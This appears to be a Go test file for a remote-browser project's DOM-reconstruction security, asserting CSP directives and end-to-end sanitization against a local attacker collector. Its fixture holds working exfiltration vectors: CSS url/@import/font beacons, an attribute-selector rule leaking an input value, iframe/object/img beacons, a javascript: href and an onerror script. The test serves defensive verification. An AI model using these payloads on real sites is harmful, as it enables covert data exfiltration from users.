package server

// INV-10 (v7.0) reconstruction attack-surface mitigation tests.
//
// TestDOMReconstructionCSP* are fast, no-browser template assertions proving the
// reconstruction-iframe CSP is served for (and ONLY for) the opt-in DOM transport
// — the "mitigation present" invariant AND its ADDITIVE-ONLY corollary (pixel/tile
// transports carry NO new CSP header, so the pixel path is unaffected — INV-11).
//
// TestDOMReconstructionSanitizationE2E is the browser end-to-end proof (requireChromium)
// that the CSP is actually INHERITED + ENFORCED in rrweb's about:blank mirror iframe:
// a page packed with beacon/exfil vectors reconstructs, but the CLIENT makes ZERO
// direct network requests to the attacker origin (every subresource is either
// producer-rewritten to same-origin /proxy or CSP-blocked), a legitimate proxied
// asset still loads (GO/HYBRID fidelity intact), and no target JS executes (UI-02).

import (
	"bytes"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/go-rod/rod"

	"github.com/postfix/GlassGate/internal/config"
)

// renderBrowserPage renders browser.html for the given transport (the same path
// handleBrowser uses) so the CSP-presence invariant is asserted on the real template.
func renderBrowserPage(t *testing.T, transport string) string {
	t.Helper()
	var buf bytes.Buffer
	if err := browserTmpl.Execute(&buf, browserPageData{UI: config.Defaults().UI, Transport: transport}); err != nil {
		t.Fatalf("render browser.html (transport=%s): %v", transport, err)
	}
	return buf.String()
}

func TestDOMReconstructionCSPPresent(t *testing.T) {
	page := renderBrowserPage(t, "dom")
	if !strings.Contains(page, `http-equiv="Content-Security-Policy"`) {
		t.Fatalf("DOM transport browser.html carries NO reconstruction CSP (INV-10 mitigation missing):\n%s", page)
	}
	// The load-bearing directives that bound the mirror to GlassGate's own origin.
	for _, want := range []string{
		"default-src 'none'",
		"img-src 'self' data:",
		"style-src 'self' 'unsafe-inline'",
		"font-src 'self' data:",
		"media-src 'self' data:",
		"connect-src 'self'",
		"form-action 'none'",
		"base-uri 'none'",
		"frame-src 'none'",
		"object-src 'none'",
	} {
		if !strings.Contains(page, want) {
			t.Errorf("reconstruction CSP missing directive %q", want)
		}
	}
}

func TestDOMReconstructionCSPAbsentForPixelTransports(t *testing.T) {
	// ADDITIVE-ONLY / INV-11: no pixel/tile transport gets the reconstruction CSP
	// (it constrains only the DOM mirror; the pixel path stays byte-identical).
	for _, tr := range []string{"ws-binary", "ws-base64", "tile", "auto"} {
		page := renderBrowserPage(t, tr)
		if strings.Contains(page, "Content-Security-Policy") {
			t.Errorf("transport %q wrongly carries the reconstruction CSP (INV-11 pixel-path regression)", tr)
		}
	}
}

// beaconCollector is the attacker origin. It records every hit and classifies each
// as server-render (Referer = the fixture origin), proxy (the GlassGate /proxy
// User-Agent), or CLIENT (anything else — a direct beacon from the reconstructed
// mirror in the thin client, i.e. the exfil INV-10 must prevent).
type beaconCollector struct {
	mu          sync.Mutex
	clientHits  []string // path — DIRECT client→attacker egress (must be empty)
	proxyHits   int
	serverHits  int
	fixtureHost string
}

func (c *beaconCollector) handler() http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		c.mu.Lock()
		ua := r.Header.Get("User-Agent")
		ref := r.Header.Get("Referer")
		switch {
		case strings.Contains(ua, "GlassGate-DOM-proxy"):
			c.proxyHits++
		case c.fixtureHost != "" && strings.Contains(ref, c.fixtureHost):
			c.serverHits++ // server-side Chromium rendering the fixture
		default:
			c.clientHits = append(c.clientHits, r.URL.Path+" ref="+ref+" ua="+truncUA(ua))
		}
		c.mu.Unlock()
		// Serve a tiny valid GIF so a legit image would decode (fidelity path).
		w.Header().Set("Content-Type", "image/gif")
		_, _ = w.Write(tinyGIF)
	}
}

func truncUA(ua string) string {
	if len(ua) > 40 {
		return ua[:40]
	}
	return ua
}

// tinyGIF is a 1x1 transparent GIF (valid image bytes so a legit <img> decodes).
var tinyGIF = []byte{
	0x47, 0x49, 0x46, 0x38, 0x39, 0x61, 0x01, 0x00, 0x01, 0x00, 0x80, 0x00, 0x00,
	0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0x21, 0xf9, 0x04, 0x01, 0x00, 0x00, 0x00,
	0x00, 0x2c, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0x02, 0x02,
	0x44, 0x01, 0x00, 0x3b,
}

// TestDOMReconstructionSanitizationE2E proves the reconstruction attack-surface
// mitigations end-to-end against a live rrweb mirror.
func TestDOMReconstructionSanitizationE2E(t *testing.T) {
	// The attacker collector + a legit-asset origin (both loopback).
	coll := &beaconCollector{}
	attacker := httptest.NewServer(coll.handler())
	t.Cleanup(attacker.Close)
	legit := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "image/gif")
		_, _ = w.Write(tinyGIF)
	}))
	t.Cleanup(legit.Close)

	// The fixture packs every RESIDUAL vector (things that fetch/navigate WITHOUT
	// script). Beacons point at the attacker; one legit image points at `legit`.
	// A <script>/onerror tries to set window.__evil (UI-02 must keep it unset).
	a := attacker.URL
	fixture := `<!doctype html><html><head><meta charset="utf-8">
<style>
  #cssbg{width:10px;height:10px;background:url(` + a + `/css-bg)}
  @import "` + a + `/at-import-str";
  @import url(` + a + `/at-import-url);
  @font-face{font-family:x;src:url(` + a + `/font)}
  input[value^="s"]{background:url(` + a + `/css-exfil)}
</style></head>
<body style="margin:0">
  <div id="marker">GG-INV10-MARKER</div>
  <img id="evilimg" src="` + a + `/img-beacon">
  <img id="legitimg" src="` + legit.URL + `/legit.gif">
  <div id="cssbg"></div>
  <input id="secret" value="secretvalue">
  <link rel="preload" as="image" href="` + a + `/link-preload">
  <iframe id="evilframe" src="` + a + `/iframe-beacon" width="50" height="50"></iframe>
  <object id="evilobj" data="` + a + `/object-beacon" width="10" height="10"></object>
  <a id="jslink" href="javascript:window.__evil=1">x</a>
  <img id="onerr" src="x-nonexistent" onerror="window.__evil=1">
</body></html>`

	coll.fixtureHost = "" // set after we know the fixture server host

	ts, mgr, cfg := newDOMTransportServer(t, "shared", fixture)
	coll.mu.Lock()
	coll.fixtureHost = strings.TrimPrefix(cfg.Server.StartURL, "http://")
	coll.mu.Unlock()

	sess, err := mgr.Create()
	if err != nil {
		t.Fatalf("create session: %v", err)
	}
	br := clientBrowser(t, cfg.Browser.ChromiumPath)
	page := openClient(t, br, ts.URL+"/browser/"+sess.ID, "dom")

	// Capture top-document CSP violations + errors so a broken mirror build is
	// diagnosable (e.g. rrweb replay blocked by script-src, or a frame-src block on
	// the about:blank mirror iframe).
	_, _ = page.Eval(`() => { window.__ggCSP = []; document.addEventListener("securitypolicyviolation", function (e) { window.__ggCSP.push(e.violatedDirective + " -> " + e.blockedURI); }); window.__ggErr = []; window.addEventListener("error", function (e) { window.__ggErr.push(String(e.message || e)); }); }`)

	// The mirror must build (the marker text arrives) — the reconstruction is live.
	if !waitMirrorMarker(t, page, "marker", "GG-INV10-MARKER", time.Now().Add(25*time.Second)) {
		csp := evalStrClient(t, page, `() => JSON.stringify(window.__ggCSP || [])`)
		errs := evalStrClient(t, page, `() => JSON.stringify(window.__ggErr || [])`)
		hasIframe := evalServerBool(page, `() => { try { var r=document.getElementById("gg-dom-root"); return !!(r && r.querySelector("iframe")); } catch(e){return false;} }`)
		stats := evalStrClient(t, page, `() => JSON.stringify(window.__ggDomStats || {})`)
		t.Fatalf("mirror marker never appeared.\n  top-doc CSP violations: %s\n  top-doc errors: %s\n  mirror iframe present: %v\n  domStats: %s", csp, errs, hasIframe, stats)
	}
	// Let every beacon settle (images/frames/objects fetch on parse; give a margin).
	time.Sleep(3 * time.Second)
	// (1) DECISIVE: the CLIENT made ZERO direct requests to the attacker origin.
	coll.mu.Lock()
	clientHits := append([]string(nil), coll.clientHits...)
	proxyHits, serverHits := coll.proxyHits, coll.serverHits
	coll.mu.Unlock()
	if len(clientHits) > 0 {
		t.Errorf("CLIENT made %d direct request(s) to the attacker origin (exfil NOT contained):\n  %s",
			len(clientHits), strings.Join(clientHits, "\n  "))
	}
	t.Logf("collector: clientHits=%d proxyHits=%d serverHits=%d", len(clientHits), proxyHits, serverHits)

	// (2) Producer rewrite: the evil <img> src in the mirror is same-origin /proxy,
	// so the client only ever contacts GlassGate for it (never the attacker).
	evilSrc := evalStrClient(t, page, `() => { try { var d=window.__ggDomClient.getMirrorDoc(); var e=d.getElementById("evilimg"); return e?e.getAttribute("src"):""; } catch(e){return "ERR:"+e;} }`)
	if !strings.HasPrefix(evilSrc, "/proxy/") {
		t.Errorf("evil <img> src not producer-rewritten to /proxy: %q", evilSrc)
	}
	if strings.Contains(evilSrc, "attacker") || strings.Contains(evilSrc, strings.TrimPrefix(attacker.URL, "http://")) {
		// (a /proxy?u=<attacker> is fine — the client hits /proxy, not the attacker;
		// this only guards against a raw attacker URL left in a fetching position.)
		t.Logf("evil img proxied url (client contacts /proxy, not attacker): %s", evilSrc)
	}

	// (3) on* / javascript: neutralized at the producer.
	onerrAttr := evalStrClient(t, page, `() => { try { var d=window.__ggDomClient.getMirrorDoc(); var e=d.getElementById("onerr"); return e?(e.getAttribute("onerror")||"none"):"missing"; } catch(e){return "ERR";} }`)
	if onerrAttr != "none" {
		t.Errorf("onerror handler survived in mirror: %q", onerrAttr)
	}
	jsHref := evalStrClient(t, page, `() => { try { var d=window.__ggDomClient.getMirrorDoc(); var e=d.getElementById("jslink"); return e?e.getAttribute("href"):""; } catch(e){return "ERR";} }`)
	if strings.HasPrefix(jsHref, "javascript:") {
		t.Errorf("javascript: href survived in mirror: %q", jsHref)
	}

	// (4) UI-02 re-proven: NO target JS executed in the mirror (the sandbox has no
	// allow-scripts) — window.__evil never set, in either realm.
	if evalServerBool(page, `() => { try { var d=window.__ggDomClient.getMirrorDoc(); return !!(d && d.defaultView && d.defaultView.__evil); } catch(e){return false;} }`) {
		t.Errorf("UI-02 VIOLATED: window.__evil set inside the mirror (target JS executed)")
	}
	if evalServerBool(page, `() => !!window.__evil`) {
		t.Errorf("UI-02 VIOLATED: window.__evil set in the top client realm")
	}

	// (5) FIDELITY: the legit proxied image DID load (naturalWidth>0) — the CSP +
	// sanitization did not break GO/HYBRID rendering of a real asset.
	legitOK := false
	for deadline := time.Now().Add(8 * time.Second); time.Now().Before(deadline); {
		if evalServerBool(page, `() => { try { var d=window.__ggDomClient.getMirrorDoc(); var e=d.getElementById("legitimg"); return !!(e && e.complete && e.naturalWidth>0); } catch(e){return false;} }`) {
			legitOK = true
			break
		}
		time.Sleep(150 * time.Millisecond)
	}
	if !legitOK {
		t.Errorf("legit proxied <img> failed to load in the mirror (fidelity regression from the mitigation)")
	}
}

// waitMirrorMarker polls the mirror doc for element id → want text, returning true
// on match and false at the deadline (non-fatal, so the caller can dump diagnostics).
func waitMirrorMarker(t *testing.T, page *rod.Page, id, want string, deadline time.Time) bool {
	t.Helper()
	js := `(id) => { try { const d = window.__ggDomClient && window.__ggDomClient.getMirrorDoc(); if (!d) return ""; const e = d.getElementById(id); return e ? (e.textContent || "") : ""; } catch (e) { return ""; } }`
	for {
		res, err := page.Timeout(5*time.Second).Eval(js, id)
		if err == nil && res.Value.Str() == want {
			return true
		}
		if time.Now().After(deadline) {
			return false
		}
		time.Sleep(80 * time.Millisecond)
	}
}
